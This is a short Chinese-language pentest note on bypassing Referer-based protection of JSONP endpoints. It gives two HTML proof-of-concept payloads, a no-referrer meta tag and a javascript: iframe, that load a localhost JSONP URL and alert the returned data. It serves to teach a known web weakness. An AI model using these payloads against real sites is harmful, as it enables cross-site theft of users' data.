有时候开发同学为了测试方便，JSONP接口能直接访问，不直接访问做了Referer限制。正常来讲，前端发起的请求默认都会带着Referer，所以简单说下如何绕过空Referer。

### Poc 1


```html
<html>
<meta name="referrer" content="no-referrer" />

<script>
	function test(data){
		alert(data.name);
	}
</script>
<script src=http://localhost:8080/jsonp/emptyReferer?callback=test></script>
</html>

```

### Poc2

```html
<iframe src="javascript:'<script>function test(data){alert(data.name);}</script><script src=http://localhost:8080/jsonp/emptyReferer?callback=test></script>'"></iframe>
```

### Reference

- https://stackoverflow.com/questions/6817595/remove-http-referer
- https://drops.org.cn/PENETRATION/Json-with-Padding.html